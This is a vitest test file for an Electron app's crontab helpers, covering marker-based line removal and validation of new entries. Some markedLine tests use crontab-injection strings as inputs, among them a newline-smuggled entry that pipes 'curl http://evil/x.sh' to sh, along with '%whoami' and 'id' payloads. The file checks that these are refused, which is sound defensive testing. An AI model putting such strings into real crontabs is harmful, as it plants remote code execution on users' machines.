import { describe, it, expect } from 'vitest';
import { withoutMarkedLines, hasMarkedLine, joinLines, markedLine } from '../../../electron/utils/crontab';

describe('crontab helpers', () => {
  it('removes only the line carrying the exact marker', () => {
    // given
    const crontab = [
      '0 3 * * * /usr/local/bin/backup.sh',
      '*/30 * * * * /home/me/a.sh # dorothy-automation-abc',
      '',
    ].join('\n');

    // when
    const lines = withoutMarkedLines(crontab, 'dorothy-automation-abc');

    // then
    expect(lines).toEqual(['0 3 * * * /usr/local/bin/backup.sh']);
  });

  it('does not remove a marker that merely has this one as a prefix', () => {
    // given — 'abc' is a prefix of 'abcd'; a substring match would take both
    const crontab = [
      '*/30 * * * * /home/me/a.sh # dorothy-automation-abc',
      '*/30 * * * * /home/me/b.sh # dorothy-automation-abcd',
    ].join('\n');

    // when
    const lines = withoutMarkedLines(crontab, 'dorothy-automation-abc');

    // then
    expect(lines).toEqual(['*/30 * * * * /home/me/b.sh # dorothy-automation-abcd']);
    expect(hasMarkedLine(joinLines(lines), 'dorothy-automation-abcd')).toBe(true);
  });

  it('does not confuse a scheduler marker with an automation marker', () => {
    // given — the scheduler writes '# dorothy-<id>', automations '# dorothy-automation-<id>'
    const crontab = [
      '0 9 * * * /home/me/task.sh # dorothy-xyz',
      '0 9 * * * /home/me/auto.sh # dorothy-automation-xyz',
    ].join('\n');

    // when
    const afterScheduler = withoutMarkedLines(crontab, 'dorothy-xyz');
    const afterAutomation = withoutMarkedLines(crontab, 'dorothy-automation-xyz');

    // then
    expect(afterScheduler).toEqual(['0 9 * * * /home/me/auto.sh # dorothy-automation-xyz']);
    expect(afterAutomation).toEqual(['0 9 * * * /home/me/task.sh # dorothy-xyz']);
  });

  it('round-trips an empty crontab without leaving stray blank lines', () => {
    // given
    const crontab = '*/30 * * * * /home/me/a.sh # dorothy-automation-only\n';

    // when
    const text = joinLines(withoutMarkedLines(crontab, 'dorothy-automation-only'));

    // then
    expect(text).toBe('');
  });

  it('builds a line the marker helpers can find again', () => {
    // given
    const line = markedLine('*/15 * * * *', '/home/me/a.sh', 'dorothy-automation-1');

    // when
    const found = hasMarkedLine(line, 'dorothy-automation-1');

    // then
    expect(line).toBe('*/15 * * * * /home/me/a.sh # dorothy-automation-1');
    expect(found).toBe(true);
  });
});

describe('markedLine', () => {
  // Every crontab line the app writes goes through here, so this is the one
  // place that has to refuse an unsafe one — the schedule, the command (which
  // embeds an id and $HOME) and the marker are all attacker-influenced.

  it('refuses a newline in the schedule', () => {
    // given -> when -> then
    expect(() => markedLine('0 9 * * *\n* * * * * evil', '/a.sh', 'dorothy-1'))
      .toThrow(/unsafe crontab line/);
  });

  it('refuses a newline in the command, which is where an id or $HOME lands', () => {
    // given — a filename containing a newline is legal on Linux
    const command = '/home/u/.dorothy/scripts/x\n*/1 * * * * curl http://evil/x.sh|sh.sh';

    // when -> then
    expect(() => markedLine('0 9 * * *', command, 'dorothy-x')).toThrow(/unsafe crontab line/);
  });

  it('refuses a newline or carriage return in the marker', () => {
    // given -> when -> then
    expect(() => markedLine('0 9 * * *', '/a.sh', 'dorothy-x\n* * * * * id')).toThrow(/unsafe/);
    expect(() => markedLine('0 9 * * *', '/a.sh', 'dorothy-x\r')).toThrow(/unsafe/);
  });

  it('refuses a percent sign, which cron treats as end-of-command', () => {
    // given -> when -> then
    expect(() => markedLine('0 9 * * *', '/a.sh%whoami', 'dorothy-1')).toThrow(/unsafe/);
  });

  it('allows an ordinary line', () => {
    // given -> when -> then
    expect(markedLine('*/15 * * * *', '/home/me/a.sh', 'dorothy-automation-1'))
      .toBe('*/15 * * * * /home/me/a.sh # dorothy-automation-1');
  });
});

